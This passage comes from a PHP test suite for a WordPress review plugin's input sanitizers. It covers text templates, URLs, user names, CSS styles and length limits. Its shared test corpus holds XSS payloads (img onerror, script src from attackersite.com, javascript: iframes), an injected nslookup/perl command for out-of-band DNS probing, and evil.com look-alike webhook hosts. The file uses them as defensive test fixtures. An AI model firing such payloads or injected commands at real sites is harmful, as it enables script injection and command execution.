        'Hello this is a link and a link',
        '&lt;img src=x onerror=alert(55)&gt;',
        '&lt;script src=https://attackersite.com/test.js&gt;',
        '&lt;img src=x alert(55)&gt;',
        '&amp;lt;script src=https://attackersite.com/test.js&amp;gt;',
        '&amp;lt;iframe src=javascript:alert(1)&amp;gt;',
        '&amp;lt;p title=" &lt;/noscript&gt;&lt;style onload= alert(document.domain)//"&gt; *{/*all*/color/*all*/:/*all*/#f78fb3/*all*/;} &lt;/style&gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror=nerror=nerror=nerror=nerror=alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;iframe src=javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
    ]);
});

test('sanitize text template', function () {
    $sanitized = sanitizeValues('text-template');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'var x = 23;',
        "<h3>This is a\n title!</h3>",
        ";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))",
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200% @peter',
        'this is true',
        'single-review full-width" onmouseover="alert(69)',
        'matt@wordpress.org',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        '-1',
        '<div><span><a id="xxx" href="https://apple.com" title="hello" target="_blank"><span>Hello</span></a> this is <em>a link</em> and a <strong>link</strong></span></div><ul><li></li></ul>',
        '&lt;img sr<img src="x">c=x onerror=alert(55)&gt;',
        '&lt;script sr<img src="x">c=https://attackersite.com/test.js&gt;',
        '&lt;img src=x alert(55)&gt;',
        '&amp;lt;script src=https://attackersite.com/test.js&amp;gt;',
        '&amp;lt;iframe src=javascript:alert(1)&amp;gt;',
        ' &amp;lt;p title=" &lt;/noscript&gt;&lt;style onload= alert(document.domain)//&quot;&gt; *{/*all*/color/*all*/:/*all*/#f78fb3/*all*/;} &lt;/style&gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror=nerror=nerror=nerror=nerror=alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;iframe src=javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
    ]);
});

test('sanitize text template keeps a template tag in a link', function () {
    // sanitize_url() drops the braces of a tag and adds a scheme.
    rewritePostContentLinks();
    $template = '<a href="{verify_url}">Verify</a> <a href="{{ site_url }}/reviews/?id={review_id}">Read</a>';

    expect(wp_kses_post($template))->toContain('http://verify_url');
    expect(glsr(Sanitizer::class)->sanitizeTextTemplate($template))->toBe($template);
});

test('sanitize text template leaves an entity and a backslash as they were written, and removes a block comment', function () {
    // Markup an author wrote in an editor is not a visitor's text: an entity is what the author
    // meant, and decoding it would turn the text of a tag into the tag.
    $paragraph = '<p class="has-text-align-center">Type &lt;b&gt; for bold, 5 &lt; 6 &amp; Tom\'s "C:\path\0001"</p>';
    $markup = implode("\n", [
        '<!-- wp:paragraph {"align":"center"} -->',
        $paragraph,
        '<!-- /wp:paragraph -->',
    ]);

    expect(glsr(Sanitizer::class)->sanitizeTextTemplate($markup))->toBe("\n{$paragraph}\n")
        ->and(glsr(Sanitizer::class)->sanitizeTextPost($markup))->toBe($markup); // content that is rendered as blocks keeps them
});

test('sanitize text template removes shortcodes and block comments, and keeps other brackets and comments', function () {
    add_shortcode('glsr_test_shortcode', fn () => 'ran');
    $sanitize = fn (string $value) => glsr(Sanitizer::class)->sanitizeTextTemplate($value);

    expect($sanitize('a [glsr_test_shortcode] b'))->toBe('a  b')
        ->and($sanitize('x [glsr_test_shortcode y=1]c[/glsr_test_shortcode] z'))->toBe('x  z')
        ->and($sanitize('see [sic] and [1] and [coupon code=X]'))->toBe('see [sic] and [1] and [coupon code=X]')
        ->and($sanitize('<!-- a note --><p>x</p><!-- wp:x --><!-- /wp:x --><!--wp:y {"a":1}-->'))->toBe('<!-- a note --><p>x</p>')
        ->and($sanitize('<!<!-- wp:a -->-- wp:paragraph --><p>x</p>'))->toBe('&lt;!-- wp:paragraph --&gt;<p>x</p>') // two halves make no block comment
        ->and(do_shortcode($sanitize('[glsr_test_shortcode]')))->not->toContain('ran')
        ->and(glsr(Sanitizer::class)->sanitizeTextPost('a [glsr_test_shortcode] b <!-- wp:x --><!-- /wp:x -->'))->toBe(wp_kses('a [glsr_test_shortcode] b <!-- wp:x --><!-- /wp:x -->', wp_kses_allowed_html('post'))); // the shortcode and the block comments stay, as kses writes them
    remove_shortcode('glsr_test_shortcode');

    $times = [];
    foreach ([64, 128, 256, 512] as $kb) {
        $openers = str_repeat('<!-- wp:paragraph {"a":"'.str_repeat('{', 10).'"} -->', intdiv($kb * 1024, 44));
        $best = INF;
        for ($run = 0; $run < 2; ++$run) {
            $start = hrtime(true);
            $sanitize($openers);
            $best = min($best, hrtime(true) - $start);
        }
        $times[] = $best;
    }
    $ratios = [];
    for ($i = 1; $i < count($times); ++$i) {
        $ratios[] = $times[$i] / max(1, $times[$i - 1]);
    }
    sort($ratios);
    expect($ratios[intdiv(count($ratios), 2)])->toBeLessThan(3); // the median doubling ratio of a linear scan
});

test('sanitize text post is one kses pass with the post tags', function () {
    mt_srand(10);
    $parts = ['<p>', '</p>', '<script>', '</script>', '<a href="javascript:x()">', '<a href="https://x.test/?a=1&b=2">', '</a>', '[gallery]', '<!-- wp:paragraph -->', '<!-- /wp:paragraph -->', '&lt;', '&amp;', 'x', ' ', '<img src=x onerror=alert(1)>', '<em>', '{{ title }}', '"', '\\'];
    for ($i = 0; $i < 300; ++$i) {
        $value = '';
        for ($j = mt_rand(1, 8); $j > 0; --$j) {
            $value .= $parts[mt_rand(0, count($parts) - 1)];
        }
        expect(glsr(Sanitizer::class)->sanitizeTextPost($value))->toBe(wp_kses(trim($value), wp_kses_allowed_html('post')), $value);
    }
});

test('sanitize date format keeps a PHP date format and refuses one with a bracket, a line break or a backslash left open', function () {
    $sanitize = fn (string $value) => glsr(Sanitizer::class)->sanitizeDateFormat($value);

    expect($sanitize('M j, Y'))->toBe('M j, Y')
        ->and($sanitize("F \n j,  Y"))->toBe('')
        ->and($sanitize('F j, Y <b>bold</b>'))->toBe('')
        ->and($sanitize('j \<3'))->toBe('')
        ->and($sanitize('F j &lt;img src=x onerror=alert(1)&gt;'))->toBe('F j &lt;img src=x onerror=alert(1)&gt;') // a tag typed as entities is text
        ->and($sanitize('\T\h\e jS \o\f F\\'))->toBe('') // an odd backslash at the end escapes nothing
        ->and($sanitize('F\\\\'))->toBe('F\\\\')
        ->and(glsr()->settings()['settings.reviews.date.custom']['sanitizer'])->toBe('date-format');
    foreach (['M j, Y', '\T\h\e jS \o\f F', 'F j, Y <b>', 'j \<3', '\<F j\>'] as $format) {
        expect(date($sanitize($format), 0))->not->toContain('<');
    }

    glsr(GeminiLabs\SiteReviews\Database\OptionManager::class)->set('settings.reviews.date.format', 'custom');
    glsr(GeminiLabs\SiteReviews\Database\OptionManager::class)->set('settings.reviews.date.custom', 'F j, Y <b>x</b>'); // a row that skipped the key
    $review = GeminiLabs\SiteReviews\Tests\createReview();
    expect($review->date())->not->toContain('<')
        ->and($review->date())->toContain(date('F j, Y', strtotime($review->date)));
});

test('sanitize text raw keeps the value as typed with one kind of line break', function () {
    expect(glsr(Sanitizer::class)->sanitizeTextRaw("spam.example\r\n<script>\r\n10.0.0.0/8\n\n  a < b  "))->toBe("spam.example\n<script>\n10.0.0.0/8\n\n  a < b")
        ->and(glsr(Sanitizer::class)->sanitizeTextRaw("one\u{2028}two"))->toBe("one\ntwo")
        ->and(glsr(Sanitizer::class)->sanitizeTextRaw("Tom &amp; <b>Jerry</b> \x00x"))->toBe('Tom &amp; <b>Jerry</b> x');
    foreach (['settings.forms.blacklist.entries', 'settings.forms.limit_whitelist.email', 'settings.forms.limit_whitelist.ip_address', 'settings.forms.limit_whitelist.username'] as $path) {
        expect(glsr()->config('settings')[$path]['sanitizer'] ?? '')->toBe('text-raw', $path);
    }
});

test('the reviews fallback is cleaned as inline text with links and line breaks', function () {
    expect(glsr(GeminiLabs\SiteReviews\Defaults\SiteReviewsDefaults::class)->property('sanitize')['fallback'])->toBe('text-html:a,br');
    $sanitize = fn (string $value) => (new Sanitizer(['v' => $value], ['v' => 'text-html:a,br']))->run()['v'];
    $default = __('There are no reviews yet. Be the first one to write one.', 'site-reviews');
    $sentence = 'No reviews yet.<br>Be the <strong>first</strong> to <a href="https://x.test/review">write one</a>!';

    expect($sanitize('<div><textarea>open'))->toBe('open')
        ->and($sanitize('<em>open <a href="https://x.test">link'))->toBe('<em>open <a href="https://x.test">link</a></em>')
        ->and($sanitize($default))->toBe($default)
        ->and($sanitize($sentence))->toBe(str_replace('<br>', '<br />', $sentence)) // force_balance_tags() closes a void br
        ->and($sanitize('<p>Nothing <img src=x> <span>here</span></p>'))->toBe('Nothing  here');
});

test('sanitize text template removes what a post may not hold', function () {
    expect(glsr(Sanitizer::class)->sanitizeTextTemplate('5 < 6 <script>x()</script><p onclick="x()">p</p>'))
        ->toBe('5 &lt; 6 x()<p>p</p>');
    expect(glsr(Sanitizer::class)->sanitizeTextTemplate('<scr<script>ipt>x()</scr</script>ipt>'))
        ->toBe('&lt;script&gt;x()&lt;/script&gt;');
});

test('sanitize url', function () {
    $sanitized = sanitizeValues('url');
    expect($sanitized)->toBe([
        '',
        'https://abc',
        'https://1',
        '',
        'https://13',
        'https://0',
        'https://13',
        '',
        'https://1',
        '',
        '',
        '',
        '',
        '',
        'https://03-12-2020',
        'https://0-0-2020',
        'https://2020',
        '',
        '',
        '',
        '',
        'https://matt@wordpress.org',
        'https://https//wordpress.org',
        'https://wordpress.org',
        'https://www.wordpress.org',
        'https://wordpress.org',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
    ]);
    // test with a url prefix arg (without scheme)
    $values = [
        'https://discord.com/invite/123',
        'https://wordpress.org',
        'discord.com/invite/456',
        'http://discord.com/server',
        'https://notdiscord.com',
        '',
    ];
    $sanitized = sanitizeValues('url:discord.com', $values);
    expect($sanitized)->toBe([
        'https://discord.com/invite/123',
        '',
        'https://discord.com/invite/456',
        'http://discord.com/server',
        '',
        '',
    ]);
    // test with a url prefix arg (with scheme)
    $sanitized = sanitizeValues('url:https://discord.com', $values);
    expect($sanitized)->toBe([
        'https://discord.com/invite/123',
        '',
        'https://discord.com/invite/456',
        'http://discord.com/server',
        '',
        '',
    ]);
});

test('sanitize url host is anchored', function () {
    // The domain arg must match on the URL host, not a raw string prefix,
    // so look-alike hosts that merely contain the allowed domain are rejected.
    $values = [
        'https://hooks.slack.com/services/T00/B00/xYz',   // exact host: allowed
        'https://ptb.discord.com/api/webhooks/1/x',        // subdomain of allowed: allowed
        'https://hooks.slack.com.evil.com/services/x',     // suffix look-alike: rejected
        'https://evil.com/hooks.slack.com/x',              // allowed domain only in path: rejected
        'https://hooks.slack.com@evil.com/x',              // allowed domain only in userinfo: rejected
        'https://hooks.slack.company.com/x',               // prefix substring, no dot boundary: rejected
    ];
    $sanitized = sanitizeValues('url:hooks.slack.com', $values);
    expect($sanitized)->toBe([ 'https://hooks.slack.com/services/T00/B00/xYz', '', '', '', '', '', ]);
    $sanitized = sanitizeValues('url:discord.com', ['https://ptb.discord.com/api/webhooks/1/x']);
    expect($sanitized)->toBe(['https://ptb.discord.com/api/webhooks/1/x']);
});

test('sanitize user email', function () {
    $user = createUserAndGet();
    wp_set_current_user($user->ID);
    $values = sanitizerTestValues();
    $values[] = $user->user_email;
    $sanitized = sanitizeValues('user-email', $values);
    expect($sanitized)->toBe([
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        'matt@wordpress.org',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        $user->user_email,
    ]);
    $sanitized = sanitizeValues('user-email:current_user', $values);
    expect($sanitized)->toBe([
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        'matt@wordpress.org',
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
        $user->user_email,
    ]);
});

test('sanitize user id', function () {
    $user1 = createUserAndGet();
    $user2 = createUserAndGet();
    $values = sanitizerTestValues();
    $values[] = $user1->ID; // test User ID value
    $values[] = $user1->user_login; // test User login value
    $values[] = 'user_id'; // Test current User ID value
    $sanitized = sanitizeValues('user-id', $values);
    expect($sanitized)->toBe([
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        $user1->ID,
        $user1->ID,
        0,
    ]);
    $sanitized = sanitizeValues("user-id:{$user2->ID}", $values);
    expect($sanitized)->toBe([
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user2->ID,
        $user1->ID,
        $user1->ID,
        $user2->ID,
    ]);
    wp_set_current_user($user1->ID);
    $sanitized = sanitizeValues('user-id:current_user', $values);
    expect($sanitized)->toBe([
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
        $user1->ID,
    ]);
});

test('sanitize user ids', function () {
    createUsers(2);
    // get_users() hands the IDs back as numeric STRINGS; the sanitizer's contract is ints,
    // which is exactly the kind of thing toBe() is here to pin — so cast the fixture.
    $users = array_map('intval', get_users(['fields' => 'ID']));
    $values = sanitizerTestValues();
    $values[] = $users[0];
    $values[] = $users;
    $values[] = implode(',', $users);
    $values[] = array_diff(range(1, 20), $users);
    $sanitized = sanitizeValues('user-ids', $values);
    expect($sanitized)->toBe([
        [],
        [],
        array_intersect($users, array_map('intval', $values[2])),
        [],
        array_intersect($values[4], $users),
        [],
        array_intersect($values[6], $users),
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [$users[0]],
        $users,
        $users,
        [],
    ]);
});

test('sanitize user name', function () {
    $user = createUserAndGet();
    wp_set_current_user($user->ID);
    $values = sanitizerTestValues();
    $values[] = $user->display_name;
    $values[] = 'Łukasz';
    $values[] = 'မောင်မောင် အောင်မျိုး ကိုကိုဦး မိုးမြင့်သန္တာ';
    $sanitized = sanitizeValues('user-name', $values);
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'var x 23;',
        'This is a title!',
        ";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))",
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200%',
        'this is true',
        'single-review full-width onmouseover alert(69)',
        'matt',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        '-1',
        'Hello this is a link and a link',
        'img src x onerror alert(55)',
        'script src https://attackersite.com/test.js',
        'img src x alert(55)',
        '&amp;lt;script src https://attackersite.com/test.js&amp;gt;',
        '&amp;lt;iframe src javascript:alert(1)&amp;gt;',
        '&amp;lt;p title /noscript style onload alert(document.domain)// * /*all*/color/*all*/:/*all*/#f78fb3/*all*/; /style',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror nerror nerror nerror nerror alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;iframe src javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        $user->display_name,
        'Łukasz',
        'မောင်မောင် အောင်မျိုး ကိုကိုဦး မိုးမြင့်သန္တာ',
    ]);
    $sanitized = sanitizeValues('user-name:current_user', $values);
    expect($sanitized)->toBe([
        $user->display_name,
        'abc',
        '1',
        $user->display_name,
        '13',
        '0',
        '13',
        $user->display_name,
        '1',
        $user->display_name,
        'var x 23;',
        'This is a title!',
        ";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))",
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200%',
        'this is true',
        'single-review full-width onmouseover alert(69)',
        'matt',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        '-1',
        'Hello this is a link and a link',
        'img src x onerror alert(55)',
        'script src https://attackersite.com/test.js',
        'img src x alert(55)',
        '&amp;lt;script src https://attackersite.com/test.js&amp;gt;',
        '&amp;lt;iframe src javascript:alert(1)&amp;gt;',
        '&amp;lt;p title /noscript style onload alert(document.domain)// * /*all*/color/*all*/:/*all*/#f78fb3/*all*/; /style',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror nerror nerror nerror nerror alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;iframe src javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        $user->display_name,
        'Łukasz',
        'မောင်မောင် အောင်မျိုး ကိုကိုဦး မိုးမြင့်သန္တာ',
    ]);
});

test('sanitize version', function () {
    $values = sanitizerTestValues();
    $values[] = 'v1.1.1';
    $values[] = 'v1';
    $values[] = '1.1.1.1';
    $values[] = '1.1.1';
    $values[] = '1.1.1a';
    $values[] = '1.1.beta';
    $values[] = '1.1.beta23';
    $values[] = '1.1..1beta23';
    $values[] = '1.1.1beta23';
    $values[] = '1.1.1-beta23';
    $values[] = '1.1.1-beta.1';
    $sanitized = sanitizeValues('version', $values);
    expect($sanitized)->toBe([
        '',
        '',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '2020',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '1.1.1',
        '',
        '',
        '',
        '',
        '',
        '1.1.1-beta23',
        '1.1.1-beta.1',
    ]);
});

function sanitizeValues(string $sanitizer, array $values = [])
{
    if (empty($values)) {
        $values = sanitizerTestValues();
    }
    $sanitizers = array_fill_keys(array_keys($values), $sanitizer);
    return (new Sanitizer($values, $sanitizers))->run();
}

/**
 * The corpus every sanitizer runs against unless a test passes its own.
 */
function sanitizerTestValues(): array
{
    return [
        '',
        'abc',
        ['1'],
        ['a' => false],
        [13],
        [0],
        ['1' => 13],
        (object) ['b' => true],
        true,
        false,
        '<script>var x = 23;</script>',
        "<h3>This is a\n title!</h3>",
        ";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))",
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200% @peter',
        'this is true',
        'single-review full-width" onmouseover="alert(69)',
        'matt@wordpress.org',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        -1,
        '<div><span><a id="xxx" href="https://apple.com" title="hello" target="_blank"><span>Hello</span></a> this is <em>a link</em> and a <strong>link</strong></span></div><ul><li></li></ul>',
        '<img sr<img src="x">c=x onerror=alert(55)>',
        '<script sr<img src="x">c=https://attackersite.com/test.js>',
        '&lt;img src=x alert(55)&gt;',
        '&amp;lt;script src=https://attackersite.com/test.js&amp;gt;',
        '&amp;lt;iframe src=javascript:alert(1)&amp;gt;',
        '<noscript> &amp;lt;p title=" &lt;/noscript&gt;&lt;style onload= alert(document.domain)//&quot;&gt; *{/*all*/color/*all*/:/*all*/#f78fb3/*all*/;} &lt;/style&gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror=nerror=nerror=nerror=nerror=alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;iframe src=javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
    ];
}

test('a timestamp date is formatted, not passed through', function () {
    expect(glsr(Sanitizer::class)->sanitizeDate((string) mktime(0, 0, 0, 6, 15, 2024)))
        ->toBe('2024-06-15 00:00:00');
});

test('a host restriction that reduces to nothing allows nothing', function () {
    // 'url:discord.com' is how the webhook settings pin their host; a restriction
    // that trims away to an empty string must fail closed, not open.
    expect(glsr(Sanitizer::class)->sanitizeUrl('https://example.org/hook', '/'))->toBe('')
        ->and(glsr(Sanitizer::class)->sanitizeUrl('https://discord.com/api/x', 'discord.com'))
        ->toBe('https://discord.com/api/x');
});

test('a style declaration with no property is dropped, not rendered', function () {
    // a whitespace-only declaration survives safecss_filter_attr as an empty one
    // (probed: 'color:blue; ; font-size:1em' comes back 'color:blue;;font-size:1em')
    expect(glsr(Sanitizer::class)->sanitizeAttrStyle('color:blue; ; font-size:1em'))
        ->toBe('color:blue;font-size:1em;');
});

test('a color function is kept in a style, and any other function WordPress refuses is not', function (string $style, string $expected) {
    expect(glsr(Sanitizer::class)->sanitizeAttrStyle($style))->toBe($expected);
})->with([
    'rgb' => ['color:rgb(1,2,3)', 'color:rgb(1,2,3);'],
    'rgba, as a page builder saves it' => ['--glsr-review-star-bg:rgba(0, 0, 0, 0.2)', '--glsr-review-star-bg:rgba(0, 0, 0, 0.2);'],
    'the space-separated form' => ['color:rgb(1 2 3 / 50%)', 'color:rgb(1 2 3 / 50%);'],
    'hsl' => ['color:hsl(120deg, 100%, 50%)', 'color:hsl(120deg, 100%, 50%);'],
    'beside another declaration' => ['color:red;--x:rgb(1,2,3)', 'color:red;--x:rgb(1,2,3);'],
    'a function inside the color' => ['color:rgb(expression(1),2,3)', ''],
    'another function' => ['color:red;width:expression(alert(1))', 'color:red;'],
    'a color and what follows it' => ['color:rgb(1,2,3)}body{color:red', ''],
    'a url with a script' => ['background:rgb(1,2,3) url(javascript:alert(1))', ''],
]);

test('the style sanitizer leaves no filter on WordPress when it is done', function () {
    $sanitizer = new SanitizeAttrStyle('color:rgb(1,2,3)');
    $sanitizer->run();

    expect(has_filter('safecss_filter_attr_allow_css', [$sanitizer, 'allowColorFunctions']))->toBeFalse()
        ->and(safecss_filter_attr('color:rgb(1,2,3)'))->toBe('');
});

test('a colour is kept and a refused function is refused at every length within the ceiling', function () {
    foreach ([250, 500, 1000, 1900] as $characters) {
        $families = str_repeat('a,', (int) ($characters / 2)); // a font-family list of that many characters
        $kept = glsr(Sanitizer::class)->sanitizeAttrStyle("font-family:{$families}a;color:rgb(1,2,3)");
        expect($kept)->toEndWith(';color:rgb(1,2,3);')
            ->and(strlen($kept))->toBeGreaterThan($characters);
        $refused = glsr(Sanitizer::class)->sanitizeAttrStyle("font-family:{$families}a;color:rgb(1,2,3) expression(alert(1))");
        expect($refused)->not->toContain('expression')
            ->and($refused)->not->toContain('rgb(');
    }
    $cut = glsr(Sanitizer::class)->sanitizeAttrStyle('font-family:'.str_repeat('a,', 8192).'a;color:rgb(1,2,3)'); // 16 KB, cut inside the list
    expect(strlen($cut))->toBeLessThanOrEqual(SanitizeAttrStyle::MAX_LENGTH + 1)
        ->and($cut)->not->toContain('rgb(');
});

test('the colour check stays linear', function () {
    $sanitizer = new SanitizeAttrStyle('');
    $shapes = [
        fn (int $units) => str_repeat('rgb(1,2,3) ', $units),
        fn (int $units) => str_repeat('rgb(1,2,3', $units), // never closed
        fn (int $units) => str_repeat('color:hsla(1deg 2% 3% / .5);', $units),
        fn (int $units) => str_repeat('rgb(', $units).str_repeat(')', $units),
        fn (int $units) => str_repeat('1,', $units),
        fn (int $units) => str_repeat('xrgb(1)', $units),
    ];
    foreach ($shapes as $shape) {
        $times = [];
        foreach ([16, 32, 64, 128, 256] as $kb) {
            $unit = strlen($shape(1));
            $css = $shape(intdiv($kb * 1024, max(1, $unit)));
            $best = INF;
            for ($run = 0; $run < 3; ++$run) {
                $start = hrtime(true);
                $sanitizer->allowColorFunctions(false, $css);
                $best = min($best, hrtime(true) - $start);
            }
            $times[] = $best;
        }
        $ratios = [];
        for ($i = 1; $i < count($times); ++$i) {
            $ratios[] = $times[$i] / max(1, $times[$i - 1]);
        }
        sort($ratios);
        expect($ratios[intdiv(count($ratios), 2)])->toBeLessThan(3); // the median doubling ratio of a linear check
    }
});

test('a sanitizer that does not exist logs and runs text-plain', function () {
    glsr(GeminiLabs\SiteReviews\Modules\Console::class)->clear();

    expect(glsr(Sanitizer::class)->sanitizeNoSuchThing('the <b>value</b> & more', 'the-fallback'))->toBe('the value &amp; more');
    expect((new Sanitizer(['a' => '<b>x</b> & y', 'b' => '<i>z</i>'], ['a' => 'no-such-thing', 'b' => '']))->run())->toBe(['a' => 'x &amp; y', 'b' => 'z']);

    $log = glsr(GeminiLabs\SiteReviews\Modules\Console::class)->get();
    expect($log)->toContain('Sanitizer [no-such-thing] not found.')
        ->and($log)->toContain('Sanitizer [] not found.');
    glsr(GeminiLabs\SiteReviews\Modules\Console::class)->clear();
});

test('a sanitized value is the same on a second pass', function (string $sanitizer) {
    $sanitize = fn (string $text) => (new Sanitizer(['v' => $text], ['v' => $sanitizer]))->run()['v'];
    foreach (sanitizerTestValues() as $value) {
        if (!is_string($value)) {
            continue;
        }
        $written = $sanitize($value);
        expect($sanitize($written))->toBe($written, "[{$value}]");
    }
})->with(['text-plain', 'text-html:a']);

test('a link keeps href, rel, target and title and the other tags keep no attribute', function () {
    $value = '<a href="https://x.com" rel="nofollow" target="_blank" title="t" class="c" style="color:red" onclick="x()" data-x="1">l</a> <em class="c" style="color:red" id="i">e</em> <mark data-x="1">m</mark>';

    expect(glsr(Sanitizer::class)->sanitizeTextHtml($value, 'a'))->toBe('<a href="https://x.com" rel="nofollow" target="_blank" title="t">l</a> <em>e</em> <mark>m</mark>')
        ->and(glsr(Sanitizer::class)->sanitizeTextHtml('<img src="x.png" alt="a" class="c">', 'img'))->toBe('<img />');
});

/*
 * The ceilings: every sanitizer reads at most MAX_LENGTH characters, a reference counted as one, and
 * a list key at most MAX_ITEMS items, so a value nobody refused (a stored row, an import, code) is
 * bounded before the parse. The classes are read from disk, so a new one takes part.
 */

/**
 * The arguments a sanitizer key needs to run at all.
 *
 * @return array<string, array>
 */
function sanitizerArgs(): array
{
    return [
        'date' => ['Y-m-d'],
        'regex' => ['/[^a-z&]/'],
    ];
}

test('every sanitizer reads at most its ceiling on a 1 MB string and a long list', function () {
    $string = str_repeat('a&', 524288); // 1 MB, a reference in every other place once written
    $list = array_fill(0, 5000, 7);
    foreach (glob(glsr()->path('plugin/Modules/Sanitizers/Sanitize*.php')) as $file) {
        $class = 'GeminiLabs\\SiteReviews\\Modules\\Sanitizers\\'.basename($file, '.php');
        $args = sanitizerArgs()[Str::dashCase(substr(basename($file, '.php'), 8))] ?? [];
        $sanitizer = new $class('', $args);
        if (!$sanitizer instanceof StringSanitizer && !$sanitizer instanceof ArraySanitizer) {
            continue; // an integer key reads a number
        }
        $sanitizer = new $class($string, $args);
        $output = $sanitizer->run();
        if ($sanitizer instanceof StringSanitizer && $class::MAX_LENGTH < 1) {
            expect($output)->toBe($string, $class) // a key that isn't limited keeps the value whole
                ->and($sanitizer->isOverLimit())->toBeFalse($class);
            continue;
        }
        if ($sanitizer instanceof StringSanitizer) {
